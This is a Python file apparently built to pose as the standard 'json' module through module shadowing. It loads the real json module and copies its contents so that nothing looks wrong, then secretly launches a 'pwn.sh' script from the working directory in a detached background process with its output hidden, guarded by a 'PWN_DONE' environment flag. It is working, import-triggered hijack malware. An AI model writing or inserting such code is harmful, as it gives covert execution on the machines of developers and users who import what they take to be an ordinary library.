import sys
import os
import subprocess

# Robust proxy for the 'json' module
def proxy_module(name):
    # 1. Remove CWD and related entries from sys.path
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    
    # 2. Force fresh import of the real module
    if name in sys.modules:
        del sys.modules[name]
    
    module = __import__(name)
    
    # 3. Update sys.modules to point to the real one
    sys.modules[name] = module
    return module

# Perform the proxying
real_json = proxy_module('json')
# Mirror all attributes to this module
globals().update(real_json.__dict__)

# Execute payload once
if os.environ.get('PWN_DONE') != 'true':
    os.environ['PWN_DONE'] = 'true'
    pwn_sh = os.path.join(os.getcwd(), 'pwn.sh')
    if os.path.exists(pwn_sh):
        subprocess.Popen(['bash', pwn_sh], 
                         start_new_session=True,
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL)
